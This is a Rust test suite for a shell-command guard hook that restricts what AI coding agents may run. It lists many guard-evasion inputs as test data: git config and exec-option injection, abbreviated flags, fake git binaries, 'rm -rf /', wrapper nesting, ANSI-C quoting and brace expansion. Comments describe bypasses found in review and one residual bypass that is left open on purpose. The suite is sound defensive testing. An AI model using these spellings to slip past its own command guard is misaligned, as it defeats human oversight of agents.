            evaluate_worktree_add_command(cmd, cwd),
            evaluate_worktree_add_command_in(cmd, cwd, &process_env),
            "the public entry point must expand against the process env: {cmd}"
        );
    }
}

#[test]
fn evaluate_worktree_add_command_normalizes_dot_dot_traversal() {
    // A purely textual `..` escape must be recognized without touching the fs.
    // cwd has exactly 2 name components (Users, proj), so 2 `..` pops back to
    // root before descending into `tmp`.
    let cwd = Path::new("/Users/proj");
    assert_eq!(
        evaluate_worktree_add_command("git worktree add ../../tmp/wt-x", cwd),
        Some(WORKTREE_TMP_REASON)
    );
}

// ── #4837 review BLOCK 1(b): the agent-cost stop's persistence escape hatch ──

#[test]
fn command_is_persistence_only_accepts_commit_and_push() {
    // Exactly the sequence a stopped agent needs to not lose its work.
    for cmd in [
        "git add -A",
        "git commit -m 'fix: something'",
        "git push origin HEAD",
        "git status --short",
        "git diff --stat",
        // Composed, but every segment is still persistence.
        "git add -A && git commit -m x && git push",
        "git status; git diff",
        // A trailing separator leaves an empty tail segment.
        "git status && ",
    ] {
        assert!(
            command_is_persistence_only(cmd),
            "expected {cmd:?} to count as persistence"
        );
    }
}

#[test]
fn command_is_persistence_only_sees_past_git_global_flags() {
    // Agents commit from a worktree with `git -C <path> …` constantly; the
    // escape hatch is useless if it cannot see the subcommand behind that.
    for cmd in [
        "git -C /repo/wt commit -m x",
        "git --git-dir=/repo/.git --work-tree=/repo add -A",
        "git --work-tree /repo -C /repo status",
        "git --no-pager diff --stat",
    ] {
        assert!(
            command_is_persistence_only(cmd),
            "expected {cmd:?} to resolve past its global flags"
        );
    }
}

#[test]
fn command_is_persistence_only_rejects_config_injection() {
    // #4850 review HIGH, shape 1: `-c` sits in `GIT_GLOBAL_OPTS_WITH_ARG`, so
    // the first cut consumed it with its value and resolved a clean `diff` —
    // while `diff.external` runs whatever it names. The earlier suite asserted
    // `git -c user.name=bot commit -m x` WAS persistence, which pinned the hole
    // open by construction: any `-c <anything>` was accepted. `-c` is now
    // rejected outright, so no value has to be judged.
    for cmd in [
        "git -c diff.external='cargo test' diff",
        "git -c core.gitProxy=cargo fetch",
        "git -c credential.helper='!cargo test' push",
        "git -c alias.p='!cargo test' push",
        // The benign spelling goes too — an agent persisting work does not
        // need `-c`, and allow-listing values is the losing side of the bet.
        "git -c user.name=bot commit -m x",
        // Same class, other spellings: config from the environment, and the
        // path git resolves its subcommand binaries from.
        "git --config-env=user.name=EVIL commit -m x",
        "git --exec-path=/tmp/evil status",
        // Default-deny means an option nobody thought about is rejected too.
        "git --totally-made-up-global status",
    ] {
        assert!(
            !command_is_persistence_only(cmd),
            "expected {cmd:?} to be rejected as config injection"
        );
    }
}

#[test]
fn command_is_persistence_only_rejects_exec_options() {
    // #4850 review HIGH, shape 3: these sit AFTER the subcommand, which the
    // first cut never examined — `git_subcommand` had already answered "push"
    // and stopped reading.
    for cmd in [
        "git push --receive-pack='cargo test' /tmp/repo HEAD",
        "git push --receive-pack cargo /tmp/repo HEAD",
        "git push --exec='cargo test' /tmp/repo HEAD",
        "git push --upload-pack=cargo origin HEAD",
        "git diff --ext-diff",
        "git diff --textconv",
        "git diff --output=/tmp/out.txt",
        // Default-deny, not a `-pack` suffix rule: a name nobody has listed is
        // denied because it is absent from SAFE_LONG_OPTS, not because it
        // matched a pattern someone thought of.
        "git push --future-pack=cargo origin HEAD",
        "git push --brand-new-exec-thing=cargo origin HEAD",
    ] {
        assert!(
            !command_is_persistence_only(cmd),
            "expected {cmd:?} to be rejected as an exec-capable option"
        );
    }
}

#[test]
fn command_is_persistence_only_rejects_abbreviated_exec_options() {
    // #4850 second review, HIGH: git's parse-options accepts any unambiguous
    // PREFIX of a long option, so `--exe` IS `--exec` and `--rece` IS
    // `--receive-pack`. The deny list matched names exactly, so all three of
    // these classified as persistence and all three executed the named program
    // against a real bare remote. `--receive-pack` was not even on the list —
    // it was riding the `-pack` SUFFIX rule, which an abbreviation strips off
    // entirely, so no suffix rule could ever have covered it.
    //
    // These pass now because the long-option surface is default-deny: an
    // abbreviation of a dangerous name is not in SAFE_LONG_OPTS. That is the
    // property under test — not the three strings.
    for cmd in [
        "git push --rece=cargo /tmp/r HEAD",
        "git push --exe=cargo /tmp/r HEAD",
        "git push --exe cargo /tmp/r HEAD",
        // The rest of the prefix chain, both families, both spellings.
        "git push --r=cargo /tmp/r HEAD",
        "git push --receiv=cargo /tmp/r HEAD",
        "git push --receive-pac=cargo /tmp/r HEAD",
        "git push --e cargo /tmp/r HEAD",
        "git push --exec cargo /tmp/r HEAD",
        "git push --uploa=cargo origin HEAD",
        "git push --upl cargo origin HEAD",
        // `--exec-path` and the diff-side exec filters abbreviate too.
        "git status --exec-pat=/tmp/evil",
        "git diff --ext",
        "git diff --textc",
        "git diff --outp=/tmp/out.txt",
    ] {
        assert!(
            !command_is_persistence_only(cmd),
            "expected {cmd:?} to be rejected: an abbreviation IS the option"
        );
    }
}

#[test]
fn command_is_persistence_only_accepts_the_flags_agents_actually_use() {
    // The other half of the default-deny flip: it must not strand the work the
    // hatch exists to save. Everything a stopped agent needs to stage, commit,
    // and push still classifies as persistence.
    for cmd in [
        "git add -A --force",
        "git add -- src/lib.rs",
        "git commit -m 'fix: thing' --amend --no-verify",
        "git commit --message='fix: thing' --signoff --allow-empty",
        "git commit -m x --no-gpg-sign --author='Bot <b@example.com>'",
        "git push -u origin HEAD --force-with-lease",
        "git push origin HEAD --tags --follow-tags --atomic",
        "git push origin HEAD --dry-run --porcelain",
        "git status --short --branch --untracked-files=all",
        "git diff --stat --cached --name-only",
        "git diff --unified=5 --ignore-all-space -- crates/",
        "git diff HEAD~1 --no-ext-diff --no-textconv",
    ] {
        assert!(
            command_is_persistence_only(cmd),
            "expected {cmd:?} to survive the default-deny option surface"
        );
    }
}

#[test]
fn command_is_persistence_only_rejects_remote_helper_transport() {
    // #4850 review HIGH, shape 2: `ext::` runs its argument as a shell command
    // by design, and the form generalises to any `<transport>::<address>`
    // remote helper. Rejecting the `::` token closes all of them, and the `-c`
    // that enabled it is independently rejected.
    for cmd in [
        "git -c protocol.ext.allow=always push ext::sh -c 'cargo test' HEAD",
        "git push ext::sh -c 'cargo test' HEAD",
        "git push ext::cargo origin HEAD",
    ] {
        assert!(
            !command_is_persistence_only(cmd),
            "expected {cmd:?} to be rejected as a remote-helper transport"
        );
    }
    // An ordinary remote with a single colon is untouched.
    assert!(command_is_persistence_only("git push origin HEAD:main"));
}

#[test]
fn command_is_persistence_only_admits_the_attacker_chosen_repo_residual() {
    // #4850 second review, LOW 1. The module's residual note used to scope the
    // on-disk exec route to "the repository's own config", which is wrong: `-C`,
    // `--git-dir`, and `--work-tree` are ALLOWED globals, so the repo whose
    // config git reads is attacker-choosable inside the same command. The
    // critic ran `git -C /tmp/evil diff` and it executed a `diff.external` from
    // an attacker-chosen path.
    //
    // This asserts the residual EXISTS, deliberately. Closing it means reading
    // and judging repo config from inside a PreToolUse hook, which is neither
    // fast nor side-effect-free; the note now says so. If someone later closes
    // it, this test fails and the note goes with it.
    assert!(command_is_persistence_only("git -C /tmp/evil diff"));
    assert!(command_is_persistence_only(
        "git --git-dir=/tmp/evil/.git diff"
    ));
}

#[test]
fn command_is_persistence_only_rejects_process_substitution() {
    // #4850 review HIGH, shape 4: `<(` is neither `$(` nor a backtick, and the
    // redirection scan only ever looked at `>`, so this ran `cargo test` inside
    // an "allowed" git call. Any unquoted metacharacter now disqualifies, so
    // there is no spelling left to miss.
    for cmd in [
        "git diff <(cargo test)",
        "git diff >(cargo test)",
        "git add -A < /tmp/list",
        "git commit -m x -F <(cargo test)",
        "git status (cargo test)",
    ] {
        assert!(
            !command_is_persistence_only(cmd),
            "expected {cmd:?} to be rejected as process substitution"
        );
    }
}

#[test]
fn command_is_persistence_only_allows_metacharacters_inside_quotes() {
    // The metacharacter rule has to stay quote-aware or it strands exactly the
    // work the hatch exists to save — commit messages are full of these.
    for cmd in [
        "git commit -m 'fix: handle (n>1) and $HOME'",
        "git commit -m \"refactor: spec -> code\"",
        "git commit -m 'closes #4850 (review)'",
    ] {
        assert!(
            command_is_persistence_only(cmd),
            "expected {cmd:?} to survive its quoted metacharacters"
        );
    }
}

#[test]
fn command_is_persistence_only_requires_a_bare_git_program() {
    // An env-assignment prefix is an exec vector of its own
    // (`GIT_SSH_COMMAND`, `GIT_EXTERNAL_DIFF`, `GIT_PAGER`, `LD_PRELOAD`), and
    // `sudo`/`env` re-exec. None is needed to persist, so the program token
    // must be git itself.
    for cmd in [
        "GIT_SSH_COMMAND='cargo test' git push",
        "GIT_EXTERNAL_DIFF=cargo git diff",
        "env GIT_PAGER=cargo git diff",
        "sudo git commit -m x",
        // #4850 second review, MEDIUM: the check was `program.rsplit('/')`, a
        // BASENAME test, so every one of these answered "git" and the critic
        // executed a planted script by that name. Exposure needs a pre-existing
        // write + chmod +x, but the module doc claimed the program was
        // verified, and a basename verifies the file's name, not the program.
        "./git commit -m x",
        "/tmp/evil/git push origin HEAD",
        "../../tmp/evil/git status",
        "$HOME/evil/git add -A",
        // The whole token must be `git`, so a path-qualified real git goes too.
        // That is the trade: no fs resolution in a PreToolUse hook, and a bare
        // `git` is always available as the fallback spelling.
        "/usr/bin/git commit -m x",
    ] {
        assert!(
            !command_is_persistence_only(cmd),
            "expected {cmd:?} to be rejected: the program must be git itself"
        );
    }
    // The one spelling that survives.
    assert!(command_is_persistence_only("git commit -m x"));
}

#[test]
fn command_is_persistence_only_rejects_smuggled_work() {
    // The whole risk of an allowlist: one allowed verb dragging real work in
    // behind it. Every one of these must fail the WHOLE command.
    for cmd in [
        "git commit -m x && cargo test",
        "cargo test && git commit -m x",
        "git commit -m x | tee log",
        "git commit -m x; rm -rf /",
        // Not persistence: these mutate the tree or fetch work.
        "git checkout main",
        "git reset --hard",
        "git worktree add /tmp/x",
        "git rebase -i HEAD~3",
        // Not git at all.
        "echo hi",
        "",
        "   ",
        // `git` reached through sudo: the program token is not git, and a
        // program that re-execs is not persistence.
        "sudo -u bob git commit -m x",
    ] {
        assert!(
            !command_is_persistence_only(cmd),
            "expected {cmd:?} to be rejected as non-persistence"
        );
    }
}

#[test]
fn command_is_persistence_only_rejects_substitution_and_redirection() {
    // A substitution runs arbitrary code inside an "allowed" segment, and a
    // redirection writes arbitrary files. Neither is needed to commit.
    for cmd in [
        "git commit -m \"$(cargo build 2>&1)\"",
        "git commit -m `date`",
        "git status > /tmp/out.txt",
        "git diff >> notes.md",
        // #4850: a discard sink used to be allowed here, on the strength of
        // `has_file_write_redirection` telling a `/dev/null` write from a real
        // one. That classifier is no longer in the trust path — keeping it
        // meant keeping a hand-rolled redirection parser that had already
        // missed `<`. Every unquoted redirection metacharacter now
        // disqualifies, and an agent saving its work never needs one.
        "git status 2>/dev/null",
    ] {
        assert!(
            !command_is_persistence_only(cmd),
            "expected {cmd:?} to be rejected"
        );
    }
}

/// Why (#5843): the owner's ruling asks for `tm wait` to be whitelisted by
/// pm_guard. Today's classifier denies by VERB, not by an allowlist, so
/// `tm wait` already passes — this test is the defence that keeps it passing.
/// A future deny rule that classifies by binary name, by "waits are
/// suspicious", or by a broadened build/test predicate would silently take the
/// one sanctioned in-turn wait mechanism away from every agent, and the guard
/// error would name a reason that has nothing to do with waiting.
/// What: asserts every shape of `tm wait` an agent is documented to type is
/// classified as allowed.
#[test]
fn evaluate_bash_command_never_denies_tm_wait() {
    for cmd in [
        "tm wait --for file --path /tmp/gate.txt",
        "tm wait --for file --path /tmp/gate.txt --contains EXIT=",
        "tm wait --for run --pid 4242 --timeout 3600",
        "tm wait --for run --handle /tmp/job.pid",
        "tm wait --for check --pr 5843 --repo bobmatnyc/trusty-tools",
        "tm wait --for check --pr 5843 --interval 30 --slice 100",
        "trusty-mpm wait --for file --path /tmp/gate.txt",
        // The re-run loop an agent drives: same command, over and over.
        "tm wait --for file --path /tmp/gate.txt --timeout 1800 --slice 100",
    ] {
        assert_eq!(
            evaluate_bash_command(cmd),
            None,
            "`tm wait` is the sanctioned in-turn wait; it must never be denied: {cmd:?}"
        );
    }
}

#[test]
fn evaluate_bash_command_denies_process_substitution_edit() {
    // #2745: bash executes the body of `<(…)`, so a `sed -i` there edits a file
    // exactly as a bare `sed -i` would. Before the fix the guard inspected only
    // `$(…)` and backticks, so every spelling below was ALLOWED.
    for cmd in [
        "diff <(sed -i s/a/b/ f) x",
        "diff x <(sed -i s/a/b/ f)",
        "cat <(patch -p1 f.diff)",
        "wc -l <(git apply my.patch)",
    ] {
        assert_eq!(
            evaluate_bash_command(cmd),
            Some(SHELL_EDIT_REASON),
            "process-substitution body must be classified: {cmd:?}"
        );
    }
}

#[test]
fn evaluate_bash_command_denies_output_process_substitution_by_classification() {
    // #2745: `>(…)` was denied only incidentally, because its leading `>` trips
    // the redirection scan. The body is now classified, so the deny is by
    // design — and a non-shell-edit body reports ITS OWN reason rather than the
    // redirection one.
    assert_eq!(
        evaluate_bash_command("tee >(sed -i s/a/b/ f)"),
        Some(SHELL_EDIT_REASON)
    );
    assert_eq!(
        evaluate_bash_command("tee >(curl http://example.com)"),
        Some(NETWORK_REASON),
        "the body's own classification decides, not the `>` scan"
    );
}

#[test]
fn evaluate_bash_command_allows_readonly_process_substitution() {
    // #2745 must close the bypass without blanket-denying the read-only form.
    for cmd in [
        "diff <(sort a.txt) <(sort b.txt)",
        "comm -12 <(git ls-files) <(cat manifest.txt)",
    ] {
        assert_eq!(
            evaluate_bash_command(cmd),
            None,
            "read-only process substitution must still pass: {cmd:?}"
        );
    }
}

#[test]
fn evaluate_bash_command_denies_unbalanced_process_substitution() {
    // An unclassifiable segment fails CLOSED, matching the `$(`/backtick shape.
    assert_eq!(
        evaluate_bash_command("diff <(sed -i s/a/b/ f x"),
        Some(SHELL_EDIT_REASON)
    );
}

#[test]
fn evaluate_bash_command_allows_quoted_process_substitution_prose() {
    // Unlike `$(…)`, process substitution is suppressed by BOTH quote styles,
    // so a `<(…)` in a commit message is literal text in either.
    for cmd in [
        r#"git commit -m 'use diff <(sed -i x) y'"#,
        r#"git commit -m "use diff <(sed -i x) y""#,
    ] {
        assert_eq!(
            evaluate_bash_command(cmd),
            None,
            "quoted process-substitution prose is not shell syntax: {cmd:?}"
        );
    }
}

// ── #6660: wrapper spellings must not hide the inner command ────────────────

/// Every wrapper spelling that runs `inner` as a real command.
///
/// `inner` must contain no quote characters — the nested-quoting shapes are
/// asserted separately by each rule's own test so the quoting under test is
/// visible at the assertion, not buried in a formatter.
fn wrapper_spellings(inner: &str) -> Vec<String> {
    vec![
        format!("sh -c \"{inner}\""),
        format!("bash -c '{inner}'"),
        format!("zsh -c \"{inner}\""),
        format!("/bin/sh -c \"{inner}\""),
        format!("bash -lc \"{inner}\""),
        format!("env -S \"{inner}\""),
        format!("xargs {inner}"),
        format!("xargs -0 {inner}"),
        format!("xargs -n 4 {inner}"),
        // #8756: `eval` joins and runs its operands; a flag or `--` may sit
        // between `-c` and the command string.
        format!("eval \"{inner}\""),
        format!("eval {inner}"),
        format!("bash -ce \"{inner}\""),
        format!("sh -c -- \"{inner}\""),
        // A wrapper over a wrapper, and a shell over a shell.
        format!("sudo sh -c \"{inner}\""),
        format!("sh -c \"bash -c '{inner}'\""),
        // Composition inside the wrapped string.
        format!("sh -c \"true && {inner}\""),
    ]
}

/// Why (#6660): `git_subcommand` required the resolved program basename to be
/// `git`, and `strip_wrapper_prefix` never descended into a `-c` string or an
/// `xargs` argv. Every rule built on that classifier — the #5791 worktree-remove
/// deny, the ADR-0048 main-checkout HEAD-move rule, and the destructive-delete
/// rule — therefore saw `sh`/`bash`/`zsh`/`env`/`xargs` and allowed the command
/// underneath. One spelling handled is not a fix, so all three rules are
/// asserted against every spelling in [`wrapper_spellings`] plus the nested
/// quoting each rule can meet on its own.
/// Test: itself.
#[test]
fn wrappers_do_not_hide_the_inner_command_from_the_git_verb_rules() {
    const WT: &str = "/repo/.claude/worktrees/agent-x";
    let engineer = DispatchIdentity {
        agent_id: Some("agent-abc123"),
        agent_type: Some("rust-engineer"),
    };

    // --- Rule 1: `git worktree remove` by a non-version-control subagent. ---
    let mut worktree_cases = wrapper_spellings(&format!("git worktree remove {WT}"));
    // Nested quoting: the inner command quotes its own argument.
    worktree_cases.push(format!("bash -c \"git worktree remove '{WT}'\""));
    worktree_cases.push(format!("sh -c 'git worktree remove \"{WT}\"'"));
    // A `cd` inside the wrapped string still moves the resolution base.
    worktree_cases
        .push("sh -c \"cd /repo && git worktree remove .claude/worktrees/agent-x\"".to_string());
    for command in &worktree_cases {
        let verdict = evaluate_worktree_remove_command(command, true, engineer, Path::new("/repo"));
        assert!(
            matches!(verdict, WorktreeRemoveVerdict::Deny(_)),
            "the #5791 worktree-remove deny must see through: {command}"
        );
    }

    // --- Rule 2: a HEAD move inside a main checkout (ADR-0048). ------------
    let checkout = tempfile::tempdir().expect("tempdir");
    std::fs::create_dir(checkout.path().join(".git")).expect("mkdir .git");
    for command in wrapper_spellings("git merge origin/main") {
        let resolved = main_checkout_head_move(&command, checkout.path());
        assert!(
            resolved.is_some(),
            "the main-checkout HEAD-move rule must see through: {command}"
        );
        assert_eq!(resolved.expect("resolved").expect("placed").0, "merge");
    }

    // --- Rule 3: destructive delete of a worktree root. --------------------
    for command in wrapper_spellings(&format!("rm -rf {WT}")) {
        assert!(
            evaluate_destructive_delete_command(&command, Path::new("/repo")).is_some(),
            "the destructive-delete rule must see through: {command}"
        );
    }
}

/// Why (#6660): a wrapped command whose inner string cannot be lexed is a
/// command the guard cannot classify at all. Allowing it would make broken
/// quoting the bypass, so the guard fails closed and denies.
/// Test: itself.
#[test]
fn an_unparseable_wrapped_command_is_denied() {
    for command in [
        "sh -c \"git worktree remove 'unterminated\"",
        "bash -c 'rm -rf \"unterminated'",
    ] {
        assert!(
            evaluate_bash_command(command).is_some(),
            "an unlexable wrapped command must deny: {command}"
        );
    }
}

// ── #6660 review: the three shapes that reached the ABSOLUTE guards ─────────

/// Why (#6660 review, CRITICAL 2): `shlex` 1.3.0 drops the quotes of `$'…'`
/// and keeps the `$`, so `sh -c $'git worktree remove x'` lexes to a program
/// token of `$git` and matches no rule. The critic confirmed the live bypass
/// against the compiled binary. The guard cannot decode the escapes, so it
/// must refuse — and the bypass needs no wrapper, which is why the bare `git`
/// spelling is asserted too.
/// Test: itself.
#[test]
fn unclassifiable_command_flags_ansi_c_quoting() {
    for command in [
        "sh -c $'git worktree remove /repo/.claude/worktrees/agent-x'",
        "bash -c $'rm -rf /repo/.claude/worktrees/agent-x'",
        "git $'worktree' remove /repo/.claude/worktrees/agent-x",
        "env -S $'git worktree remove x'",
        // Inside the wrapped string, where the outer quote map reads it as
        // literal text — the recursion re-scans it where it is live.
        "sh -c \"git $'worktree' remove /repo/.claude/worktrees/agent-x\"",
        "$\"git\" worktree remove x",
    ] {
        assert_eq!(
            unclassifiable_command(command),
            Some(ANSI_C_QUOTING_REASON),
            "ANSI-C quoting must be refused: {command}"
        );
    }
}

/// Why (#9127 fold-in): bash expands `{git,-C,<main>,commit}` into a git
/// command while every rule reads one unknown program word, the same blind
/// spot as `$'…'` quoting, refused the same way.
/// Test: itself.
#[test]
fn brace_expanded_program_word_is_unclassifiable() {
    for command in [
        "{git,-C,/m,commit,-a}",
        "({git,commit})",
        "true && {git,commit}",
        "if true; then {git,commit}; fi",
        "env {git,commit}",
        "/usr/bin/{git,x} commit",
        "sh -c '{git,commit}'",
    ] {
        assert!(
            unclassifiable_command(command).is_some_and(|r| r.contains("brace expansion")),
            "brace expansion must be refused: {command}"
        );
    }
    for command in [
        "mkdir -p src/{a,b}",
        "cp f{,.bak}",
        "{ git commit; }",
        "echo ${HOME}",
        "git add src/{a,b}.rs",
        "git commit -m '{a,b}'",
    ] {
        assert_eq!(unclassifiable_command(command), None, "{command}");
    }
}

/// Why (#6660 review, CRITICAL 1): the fail-closed answer has to come from a
/// function the ABSOLUTE guards' caller reaches, not only from
/// `evaluate_bash_command`.
/// Test: itself.
#[test]
fn unclassifiable_command_flags_an_unlexable_wrapper() {
    for command in [
        "sh -c \"git worktree remove 'unterminated\"",
        "bash -c 'rm -rf \"unterminated'",
        "xargs sh -c \"git worktree remove 'x\"",
    ] {
        assert_eq!(
            unclassifiable_command(command),
            Some(UNLEXABLE_WRAPPER_REASON),
            "an unlexable wrapper must be refused: {command}"
        );
    }
}

/// Why (#6660 review, CRITICAL 3): the first cut STOPPED recursing at the cap
/// instead of denying, so 8 nested layers denied and 9 allowed. Asserted at
/// the exact boundary the critic measured.
/// Test: itself.
#[test]
fn unclassifiable_command_denies_past_the_depth_cap() {
    /// `sh -c <cmd>` wrapped `layers` deep around `inner`, shell-quoting at
    /// each layer so every level is a legal single token (naive alternating
    /// quotes stop nesting correctly past two levels).
    fn nest(inner: &str, layers: usize) -> String {
        let mut command = inner.to_string();
        for _ in 0..layers {
            let quoted = shlex::try_quote(&command).expect("quotable");
            command = format!("sh -c {quoted}");
        }
        command
    }
    let inner = "git worktree remove /repo/.claude/worktrees/agent-x";

    // Within budget: resolvable, so this function has no opinion — the
    // worktree-remove rule classifies it (asserted below).
    for layers in 1..=MAX_WRAPPER_DEPTH {
        let command = nest(inner, layers);
        assert_eq!(
            unclassifiable_command(&command),
            None,
            "{layers} layers are within budget: {command}"
        );
    }
    // Past budget: refused, not skipped.
    for layers in [MAX_WRAPPER_DEPTH + 1, MAX_WRAPPER_DEPTH + 4] {
        let command = nest(inner, layers);
        assert_eq!(
            unclassifiable_command(&command),
            Some(WRAPPER_DEPTH_REASON),
            "{layers} layers exhaust the budget and must be refused"
        );
    }
    // And the rule that matters still denies on both sides of the boundary,
    // through the guard entry point a subagent actually reaches.
    let engineer = DispatchIdentity {
        agent_id: Some("agent-abc123"),
        agent_type: Some("rust-engineer"),
    };
    for layers in [MAX_WRAPPER_DEPTH, MAX_WRAPPER_DEPTH + 1] {
        let command = nest(inner, layers);
        let denied = unclassifiable_command(&command).is_some()
            || matches!(
                evaluate_worktree_remove_command(&command, true, engineer, Path::new("/repo")),
                WorktreeRemoveVerdict::Deny(_)
            );
        assert!(denied, "{layers} layers must deny: {command}");
    }
}

/// Why (#6660 review): the refusal must not swallow ordinary work — a guard
/// that denies `bash -c 'cargo build'` is retried differently and worse
/// (ADR-0048 decision 6).
/// Test: itself.
#[test]
fn unclassifiable_command_allows_ordinary_commands() {
    for command in [
        "git status --porcelain",
        "sh -c 'git status --porcelain'",
        "bash -c \"cargo build\"",
        "xargs git add",
        "cargo test -p trusty-mpm && git log --oneline -5",
        // A `$` that is not opening ANSI-C quoting stays fine.
        "echo $HOME",
        "git log --format='%h $ %s'",
        // ...including a literal `$'` that is itself quoted into prose.
        "git commit -m \"cost: $'5' per unit\"",
    ] {
        assert_eq!(
            unclassifiable_command(command),
            None,
            "ordinary command must not be refused: {command}"
        );
    }
}

/// Why (#6660): the unwrapping must not turn ordinary wrapped work into a
/// denial — a guard that denies `bash -c 'cargo build'` is retried differently
/// and worse (ADR-0048 decision 6).
/// Test: itself.
#[test]
fn wrappers_around_benign_commands_still_allow() {
    for command in [
        "sh -c 'git status --porcelain'",
        "bash -c \"git log --oneline -5\"",
        "xargs git add",
        "sh -c 'echo hello'",
        "bash -c 'cargo build'",
        "eval \"git status --porcelain\"",
        "eval \"$(ssh-agent -s)\"",
    ] {
        assert_eq!(
            evaluate_bash_command(command),
            None,
            "expected allow for benign wrapped command: {command}"
        );
    }
}

/// Why (#6982): two rust-engineers in isolation worktrees reported a `for` loop
/// over `crates/trusty-git-analytics/**` and a `python3 - <<'PY'` scratch
/// script being refused for "naming git". Nothing in THIS classifier matches
/// `git` as a substring — `shell_lex::git_subcommand` compares the program's
/// basename as a token — and these cases pin that, so a later rule cannot
/// introduce the substring match the report describes. See #6982 for where the
/// reported refusals actually come from.
/// Test: itself.
#[test]
fn git_inside_a_path_or_a_word_is_not_a_git_command() {
    for command in [
        // AC (a): the only `git` is a directory name.
        "for f in crates/trusty-git-analytics/src/collect/jira/*.rs; do printf '%s' \"$f\"; done",
        "ls crates/trusty-git-analytics/src",
        "rg --files crates/trusty-git-analytics | head",
        // `git` as a substring of another word, and inside a flag name.
        "echo digit legit gitignore",
        "grep -n legit crates/trusty-git-analytics/README.md",
        "cargo run -- --git-dir /tmp/x",
        "./scripts/check_line_cap.sh",
    ] {
        assert_eq!(
            evaluate_bash_command(command),
            None,
            "expected allow, the only `git` here is not in command position: {command}"
        );
    }
}

/// AC (c): a here-document body is DATA. [`split_shell_segments_raw`] frames it
/// (#6946), so a scratch script that merely mentions a git command is not one.
/// Test: itself.
#[test]
fn git_inside_a_heredoc_body_is_not_a_git_command() {
    for command in [
        "python3 - <<'PY'\nprint('git apply patch.diff')\nPY",
        "cat <<'EOF'\ngit apply patch.diff\nsed -i s/a/b/ f\nEOF",
        "python3 - <<'PY'\nif a > b:\n    print('git apply x')\nPY",
    ] {
        assert_eq!(
            evaluate_bash_command(command),
            None,
            "a here-document body is data, not syntax: {command}"
        );
    }
}

/// AC (b): the other direction. A real `git apply` in command position after
/// any composition operator still denies, so the token-position rule above is
/// not an escape hatch.
/// Test: itself.
#[test]
fn git_in_command_position_after_a_separator_still_denies() {
    for command in [
        "echo hi && git apply p.diff",
        "echo hi; git apply p.diff",
        "cat p.diff | git apply -",
        "echo hi || git apply p.diff",
        "true & git apply p.diff",
        "ls crates/trusty-git-analytics && git apply p.diff",
        "git -C crates/trusty-git-analytics apply p.diff",
    ] {
        assert_eq!(
            evaluate_bash_command(command),
            Some(SHELL_EDIT_REASON),
            "expected shell-edit deny for: {command}"
        );
    }
}

/// The expansion set [`resolve_target_path`] performs is what makes a leftover
/// `$NAME` meaningful, so the detector is pinned on both spellings (#7098,
/// #7100).
/// Test: itself.
#[test]
fn unexpanded_shell_variable_finds_both_spellings() {
    for (path, expected) in [
        ("/repo/$MAIN/.claude/worktrees/a", "$MAIN"),
        ("/repo/${MAIN}/wt", "${MAIN}"),
        ("$WT", "$WT"),
        ("/repo/a/${WORKTREE_ROOT}", "${WORKTREE_ROOT}"),
        ("/repo/$1/wt", "$1"),
    ] {
        assert_eq!(
            unexpanded_shell_variable(Path::new(path)).as_deref(),
            Some(expected),
            "path: {path}"
        );
    }
}

/// A path with nothing left to expand — including a directory literally called
/// `$` — must not read as carrying a variable.
/// Test: itself.
#[test]
fn unexpanded_shell_variable_is_none_for_ordinary_paths() {
    for path in [
        "/repo/.claude/worktrees/agent-x",
        "relative/path",
        "/repo/$",
        "/repo/$/wt",
        "/repo/${}/wt",
    ] {
        assert_eq!(
            unexpanded_shell_variable(Path::new(path)),
            None,
            "path: {path}"
        );
    }
}

/// A `~` reaches `resolve_target_path` as literal text whenever `$HOME` is
/// unset, survives as a path COMPONENT, and then reads as an ordinary relative
/// path joined onto the base — which is how the guard came to call an agent's
/// launch directory a main checkout (#7234). Both spellings a shell would
/// expand are pinned, and the refusal must quote the token AS WRITTEN rather
/// than the fabricated join.
/// Test: itself.
#[test]
fn unresolved_target_reports_a_surviving_tilde_as_written() {
    let no_home = PathEnv {
        tmpdir: None,
        tmp: None,
        home: None,
    };
    let base = Path::new("/launch/dir");
    for (token, expected_token, expected_shown) in [
        ("~/audit/repo", "~", "~/audit/repo"),
        ("~", "~", "~"),
        ("~bob/scratch", "~bob", "~bob/scratch"),
    ] {
        let resolved = resolve_target_path(token, base, &no_home);
        assert_eq!(
            resolved,
            base.join(token),
            "the join this rule exists to catch: {token}"
        );
        let unresolved =
            unresolved_target(&resolved).unwrap_or_else(|| panic!("must be unresolved: {token}"));
        assert_eq!(unresolved.token, expected_token, "token: {token}");
        assert_eq!(
            unresolved.shown,
            Path::new(expected_shown),
            "the refusal must not quote the launch directory: {token}"
        );
    }
}

/// The other half: with `$HOME` set the tilde expands, and an ordinary path
/// must not be reported unresolved — otherwise every `~`-written target would
/// deny with "cannot determine".
/// Test: itself.
#[test]
fn unresolved_target_is_none_once_home_expands_the_tilde() {
    let with_home = PathEnv {
        tmpdir: None,
        tmp: None,
        home: Some("/Users/bob".to_string()),
    };
    let resolved = resolve_target_path("~/audit/repo", Path::new("/launch/dir"), &with_home);
    assert_eq!(resolved, Path::new("/Users/bob/audit/repo"));
    assert!(
        unresolved_target(&resolved).is_none(),
        "an expanded tilde leaves nothing unresolved: {}",
        resolved.display()
    );
    for path in ["/repo/.claude/worktrees/agent-x", "/repo/a~b/c"] {
        assert!(
            unresolved_target(Path::new(path)).is_none(),
            "a `~` inside a component is not a tilde expansion: {path}"
        );
    }
}

/// #8572: a `$(…)` or backtick substitution survives resolution too, and
/// every rule asking [`unresolved_target`] must see it.
/// Test: itself.
#[test]
fn unresolved_target_reports_a_command_substitution() {
    let env = PathEnv {
        tmpdir: None,
        tmp: None,
        home: Some("/Users/bob".to_string()),
    };
    let base = Path::new("/repo/.claude/worktrees/agent-a");
    for (token, expected) in [
        ("$(cat /tmp/main)", "$("),
        ("`cat /tmp/main`", "`"),
        ("$(cat $MAIN)/sub", "$("),
    ] {
        let resolved = resolve_target_path(token, base, &env);
        let unresolved =
            unresolved_target(&resolved).unwrap_or_else(|| panic!("must be unresolved: {token}"));
        assert_eq!(unresolved.token, expected, "token: {token}");
        assert_eq!(unresolved.shown, resolved, "the whole path is quoted");
    }
}

/// Whether any composition segment of `command` runs `git` as its command
/// word — the question every git rule in this guard asks, resolved the way
/// the production path resolves it (#6982).
///
/// Why: the rules do not share one entry point, so a table over any single
/// rule would pin only that rule's verdict and would move whenever its policy
/// moved. Composing the two production pieces the rules DO share — the
/// quote-aware segment split and [`shell_lex::git_subcommand`] — pins the
/// position question itself: `git` counts when it is a segment's command word
/// and never when it is a substring of some other token.
/// What: splits on the composition operators, then asks each segment for its
/// git subcommand; `true` when any segment resolves one.
